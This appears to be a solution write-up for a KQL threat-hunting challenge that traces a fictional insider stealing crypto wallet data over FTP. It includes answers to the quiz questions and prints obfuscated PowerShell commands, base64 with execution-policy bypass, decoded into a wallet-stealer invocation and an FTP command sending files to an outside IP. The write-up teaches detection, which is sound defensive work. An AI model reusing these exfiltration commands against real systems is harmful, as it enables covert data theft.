Encrytodera has decided to switch from Email to Tiktok as their primary work communication platform. That's right, all communications in the future of Encryptodera will be recorded in 12 second videos - complete with fun dances 💃🏻.

In order to make sure there is enough bandwidth for this transition, the network administrator was tasked to do some research to see how much more traffic the network could handle without failing (tiktoks take a lot of bandwith you know!).

1. During this debugging process, he noticed an unusually large amount of data being sent to one IP address on February 5th

182.56.23.121

```json
{
"timestamp": "2024-02-05 13:28:33+00:00",
"src_ip": "10.10.0.2",
"src_port": 12130,
"dest_ip": "182.56.23.121",
"dest_port": 21,
"protocol": "TCP",
"bytes": 12716
}
```

---

**Q: 2. How many bytes of data were sent to that IP on the 5th?**

**Answer:** 12716

Perhaps if we eliminated this data flow, we could get the network to perform better. This would allow all the tiktoks to flow much faster!

First, we should make sure the traffic to that IP isn't business critical.

---

**Q: 3. When was data first sent to this IP? (paste the full timestamp)**

```kql
NetworkFlow
| where dest_ip == "182.56.23.121" //2024-01-21 13:28:33+00:00
```

Wow so we've been sending data to this IP for a few weeks now.

---

**Q: 4. On how many distinct days have we sent data to this IP?**

```kql
NetworkFlow
| where dest_ip == "182.56.23.121" //2024-01-21 13:28:33+00:00
| count // 27
```

That amount of data being sent is definitely sus.

---

**Q: 5. What service is used for the port to which this data is being transferred?**

```kql
NetworkFlow
| where dest_ip == "182.56.23.121"
| distinct dest_port // 21 --> Which is used for ftp
```

---

**Q: 6. What is the total amount of data transferred to this IP address?**

```kql
NetworkFlow
| where dest_ip == "182.56.23.121"
| summarize sum(bytes) // 208138
```

It's possible that this could be a common or legitimate service. Let's attempt to validate this hypothesis.

---

**Q: 7. How many distinct employees have sent data to this IP address?**

```kql
NetworkFlow
| where dest_ip == "182.56.23.121" // 10.10.0.2
```

Ok that's a major clue!

8. Whose name is linked to that IP address? Provide the employee's name.

```kql
Employees
| where ip_addr == "10.10.0.2"
| distinct name, role //Jane Smith, Cryto Bruh (Blockchain Contractor)
```

---

**Q: 9. What is that employee's role?**

**Answer:** Cryto Bruh (Blockchain Contractor)

A 'Crypto Bruh' is a new role that Encryptodera created to engage with community members across various platforms, including social media, forums, and other online channels. It's a bit unusual for a Crypto Bruh to be sending out this much data.

Management has decided it would be prudent to initiate some insider threat monitoring on Jane.

10. Let's look for any suspicious browsing activity from Jane to Encryptodera's website. Hmmm… Jane is mighty nosy!

```kql
let JaneIP = Employees
| where name contains "Jane Smith"
| distinct ip_addr;
InboundNetworkEvents
| where src_ip in (JaneIP) // cold storage crypto wallets
```

Ok something is amiss. Something is afoot!

Let's check Jane's emails to see how she plans to steal the loot!

---

**Q: 11. Who was Jane having a suspicious conversation with? (email address)**

```kql
let janeEmail = Employees
| where name contains "Jane Smith"
| distinct email_addr;
Email
| where sender in (janeEmail)
```

**Answer:** elboss@westealurcrypto.com

```json
{
"timestamp": "2024-01-20 19:10:23+00:00",
"sender": "jane_smith@encryptoderafinancial.com",
"reply_to": "jane_smith@encryptoderafinancial.com",
"recipient": "elboss@westealurcrypto.com",
"subject": "I have infiltrated the company 👀",
"verdict": "CLEAN",
"link": " "
}
```

```json
{
"timestamp": "2024-01-21 11:45:20+00:00",
"sender": "jane_smith@encryptoderafinancial.com",
"reply_to": "jane_smith@encryptoderafinancial.com",
"recipient": "elboss@westealurcrypto.com",
"subject": "will use FTP to exfil secrets 💼. Requesting FTP Server IP?",
"verdict": "CLEAN",
"link": " "
}
```

What a plan they've hatched! And they almost got away with it.

---

**Q: 12. What IP address did the boss man provide to help with smuggling the data?**

```kql
let janeEmail = Employees
| where name contains "Jane Smith"
| distinct email_addr;
Email
| where sender contains "elboss@westealurcrypto.com"
| where recipient in (janeEmail) // 182.56.23.121
```

```json
[EXTERNAL] Good job my henchmen 👺: Now steal all the crypto 🤐. muahahah
[EXTERNAL]🔐 FTP Server IP: 182.56.23.121
[EXTERNAL] 😡😡😡 WHY ARE YOU EMAILING ME FROM YOUR COMPANY EMAIL??? USE YOUR PERSONAL EMAIL!!!
[EXTERNAL] DELETE ALL EMAILS AFTER READING.... You blockhead 😔
```

Jane has a plan, oh so grand, to steal all the crypto in the land.

But she can't quite do it with an empty hand.

---

**Q: 13. What is the name of the data exfil tool Jane downloads to help with her operation?**

```kql
let janeUsername = Employees
| where name contains "Jane Smith"
| distinct username;
FileCreationEvents
| where username in (janeUsername) // ftp_client.exe
```

C:\\Users\\jasmith\\Downloads\\ftp_client.exe
C:\\Users\\jasmith\\Downloads\\crypto_stealer.exe

---

**Q: 14. What is the name of the crypto theft tool Jane downloads to help with her operation?**

**Answer:** crypto_stealer.exe

Now that Jane has the tool, she has us looking like fools.

Jane executes a command to stage the data she will steal.

---

**Q: 15. To what path does Jane point her data exfiltration tool?**

```kql
let janeUsername = Employees
| where name contains "Jane Smith"
| distinct username;
ProcessEvents
| where username in (janeUsername)
```

C:\Windows\System32\powershell.exe -Nop -ExecutionPolicy bypass -enc Y3J5cHRvX3N0ZWFsZXIuZXhlIC0tZGFpbHkgLS1pbnB1dCBcXFxcTmV0d29ya1NoYXJlXFxjcml0aWNhbF9pbmZyYXN0cnVjdHVyZVxcQ3J5cHRvX1dhbGxldF9TdG9yYWdlX0xvY2F0aW9uc1xcIC0tb3V0cHV0IEM6XFxVc2Vyc1xcamFzbWl0aFxcVG9UaGVNb29uXFw=

crypto_stealer.exe --daily --input \\\\NetworkShare\\critical_infrastructure\\Crypto_Wallet_Storage_Locations\\ --output C:\\Users\\jasmith\\ToTheMoon\\

**Answer:** C:\\Users\\jasmith\\ToTheMoon\\

C:\Windows\System32\powershell.exe -Nop -ExecutionPolicy bypass -enc KCAnXFxub29NZWhUb1RcXGh0aW1zYWpcXHNyZXNVXFw6QyBodGFwLS0gMTIxLjMyLjY1LjI4MSBwaS0tIDEyIHRyb3AtLSAibW9jLmxhaWNuYW5pZmFyZWRvdHB5cmNuZSIgbWl0Y2l2LS0gNURONEhydUZGMHRpM2s0dGxsM3dPVFlSQ2hjdW0ydG9nVSBzc2FwLS0gaHRpbXNhaiByZXN1LS0geWxpYWQtLSBleGUudG5laWxjX3B0ZicgLXNwbGl0ICcnIHwgJXskX1swXX0pIC1qb2luICcn

```powershell
( '\\nooMehToT\\htimsaj\\sresU\\:C htap-- 121.32.65.281 pi-- 12 trop-- "moc.laicnanifaredotpyrcne" mitciv-- 5DN4HruFF0ti3k4tll3wOTYRChcum2togU ssap-- htimsaj resu-- yliad-- exe.tneilc*ptf' -split '' | %{$*[0]}) -join ''
```

'' nioj- )}]0[*${% | '' tilps- 'ftp*client.exe --daily --user jasmith --pass Ugot2muchCRYTOw3llt4k3it0FFurH4ND5 --victim "encryptoderafinancial.com" --port 21 --ip 182.56.23.121 --path C:\\Users\\jasmith\\ToTheMoon\\'

crypto_stealer.exe
cmd.exe

In her final act, Jane sends all the secrets out the door.

---

**Q: 16. At what tempo does she set the tool to run? (one word)**

**Answer:** daily

**Answer:** Ugot2muchCRYTOw3llt4k3it0FFurH4ND5
